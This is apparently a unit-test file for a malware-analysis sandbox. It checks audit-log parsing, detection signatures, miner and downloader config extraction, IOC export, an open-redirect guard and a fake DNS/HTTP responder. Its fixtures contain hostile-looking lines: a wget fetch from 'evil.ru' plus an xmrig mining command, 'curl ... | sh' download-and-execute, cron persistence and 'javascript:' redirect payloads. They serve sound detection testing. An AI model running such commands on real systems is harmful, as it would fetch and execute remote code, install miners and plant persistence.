"""Unit tests for parsers, heuristics and scoring (no root / auditd needed)."""
from __future__ import annotations

from siberia import behavior, signatures
from siberia.dynamic import audit_parser, fakenet
from siberia.static import script, strings_iocs

AUDIT_SAMPLE = """\
type=SYSCALL msg=audit(1700000000.100:42): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=4 items=2 ppid=100 pid=101 auid=1000 uid=64000 comm="sh" exe="/usr/bin/dash" key="siberia"
type=EXECVE msg=audit(1700000000.100:42): argc=3 a0="sh" a1="-c" a2=63726F6E746162202D6C
type=CWD msg=audit(1700000000.100:42): cwd="/sandbox"
type=PATH msg=audit(1700000000.100:42): item=0 name="/bin/sh" nametype=NORMAL
type=SYSCALL msg=audit(1700000000.200:43): arch=c000003e syscall=257 success=no exit=-13 a0=ffffff9c a1=5 a2=241 a3=1b6 items=2 ppid=100 pid=101 uid=64000 comm="sh" exe="/usr/bin/dash" key="siberia"
type=CWD msg=audit(1700000000.200:43): cwd="/sandbox"
type=PATH msg=audit(1700000000.200:43): item=0 name="/etc/cron.d/" nametype=PARENT
type=PATH msg=audit(1700000000.200:43): item=1 name="/etc/cron.d/evil" nametype=CREATE
type=SYSCALL msg=audit(1700000000.300:44): arch=c000003e syscall=42 success=yes exit=0 a0=3 a1=7ffd a2=10 a3=0 items=0 ppid=100 pid=101 uid=64000 comm="sh" exe="/usr/bin/dash" key="siberia"
type=SOCKADDR msg=audit(1700000000.300:44): saddr=020011A2C0A80101000000000000000000
"""


def test_audit_parser_decodes_exec_open_connect() -> None:
    events = audit_parser.parse(AUDIT_SAMPLE, 1700000000.0, 1700000001.0)
    kinds = [e["kind"] for e in events]
    assert kinds == ["exec", "file_write", "net_connect"]
    assert events[0]["argv"] == ["sh", "-c", "crontab -l"]
    assert events[1]["target"] == "/etc/cron.d/evil" and events[1]["success"] is False
    assert events[2]["sockaddr"] == {"family": "inet", "ip": "192.168.1.1", "port": 4514}


def test_audit_parser_skips_events_outside_window() -> None:
    assert audit_parser.parse(AUDIT_SAMPLE, 1800000000.0, 1800000001.0) == []


def test_signatures_flag_cron_and_score_suspicious() -> None:
    events = audit_parser.parse(AUDIT_SAMPLE, 1700000000.0, 1700000001.0)
    summary = behavior.summarize({"events": events, "network": []})
    hits = signatures.evaluate({}, summary, {"filename": "x"})
    ids = {h["id"] for h in hits}
    assert {"persist_cron", "shell_exec", "c2_connect"} <= ids
    total, verdict = signatures.score(hits)
    assert total >= 2 and verdict in ("suspicious", "malicious")


def test_failed_create_falls_back_to_parent_dir() -> None:
    raw = (
        'type=SYSCALL msg=audit(1700000000.5:50): arch=c000003e syscall=257 success=no exit=-30 '
        'a0=ffffff9c a1=5 a2=241 a3=1b6 items=1 ppid=1 pid=2 uid=64000 comm="sh" exe="/bin/sh" key="siberia"\n'
        'type=PATH msg=audit(1700000000.5:50): item=0 name="/etc/cron.d/" nametype=PARENT\n')
    ev = audit_parser.parse(raw, 1700000000.0, 1700000001.0)[0]
    assert ev["kind"] == "file_write" and ev["target"] == "/etc/cron.d/"


def test_yara_meta_octal_unescape() -> None:
    from siberia.static.yara_scan import _unescape
    assert _unescape(r"\320\242\320\265\321\201\321\202 ok") == "Тест ok"


def test_password_hash_roundtrip_and_policy() -> None:
    from siberia import users
    stored = users.hash_password("Correct-horse-9")
    assert users.verify_password("Correct-horse-9", stored)
    assert not users.verify_password("wrong-password-1", stored)
    assert not users.verify_password("x", "garbage")
    for bad in ("short1", "onlyletterslong", "1234567890123"):
        try:
            users.validate_password(bad)
        except users.UserError:
            continue
        raise AssertionError(f"accepted weak password {bad}")


def test_xmrig_and_downloader_extractors(tmp_path) -> None:
    from siberia.cape import extractors
    sample = tmp_path / "s.sh"
    sample.write_bytes(b"#!/bin/sh\nwget http://evil.ru/x86 -O /tmp/a; ./xmrig -o stratum+tcp://pool.ru:3333\n")
    configs = extractors.extract_configs(sample, tmp_path, [], [])
    by_family = {c["family"]: c for c in configs}
    assert by_family["XMRig"]["pools"] == ["stratum+tcp://pool.ru:3333"]
    assert by_family["Downloader"]["payload_urls"] == ["http://evil.ru/x86"]


def test_stix_and_misp_exports() -> None:
    from siberia.cape import export
    report = {"task": {"id": 1, "sha256": "a" * 64, "filename": "x"}, "verdict": "malicious", "score": 9.0,
              "families": ["XMRig"], "mitre": ["T1496"], "iocs": {"ipv4": ["8.8.8.8"], "domain": ["evil.ru"]},
              "dynamic": {"dropped": []},
              "static": {"info": {"hashes": {"md5": "m", "sha1": "s", "sha256": "a" * 64}}}}
    bundle = export.stix_bundle(report)
    patterns = [o["pattern"] for o in bundle["objects"] if o["type"] == "indicator"]
    assert "[ipv4-addr:value = '8.8.8.8']" in patterns and len(patterns) == 3
    event = export.misp_event(report)["Event"]
    assert {"ip-dst", "domain", "sha256"} <= {a["type"] for a in event["Attribute"]}


def test_safe_next_blocks_open_redirect() -> None:
    from siberia.web.admin import _safe_next
    assert _safe_next("/task/1") == "/task/1"
    for bad in ("//evil.ru", "https://evil.ru", "/\\evil.ru", "javascript:alert(1)"):
        assert _safe_next(bad) == "/"


def test_score_clean_when_no_hits() -> None:
    assert signatures.score([]) == (0.0, "clean")


def test_ioc_mining_filters_private_ips() -> None:
    iocs = strings_iocs.mine_iocs(["connect 8.8.8.8 and 10.0.0.1", "http://evil.example.ru/x.sh"])
    assert iocs["ipv4"] == ["8.8.8.8"]
    assert "http://evil.example.ru/x.sh" in iocs["url"]


def test_script_detects_download_exec() -> None:
    res = script.analyze(b"#!/bin/sh\ncurl -s http://x.ru/a | sh\n")
    assert any(p["id"] == "download_exec" for p in res["patterns"])


def test_fakenet_dns_answer_points_to_sinkhole() -> None:
    query = (b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
             b"\x04evil\x02ru\x00\x00\x01\x00\x01")
    qname, qtype, _ = fakenet.parse_dns_qname(query)
    assert (qname, qtype) == ("evil.ru", 1)
    answer = fakenet.dns_answer(query)
    assert answer[:2] == b"\x12\x34" and answer.endswith(bytes([10, 66, 0, 1]))


def test_http_parse() -> None:
    res = fakenet.parse_http(b"GET /bot.sh HTTP/1.1\r\nHost: c2.ru\r\nUser-Agent: Wget\r\n\r\n")
    assert (res["method"], res["path"], res["host"], res["user_agent"]) == ("GET", "/bot.sh", "c2.ru", "Wget")
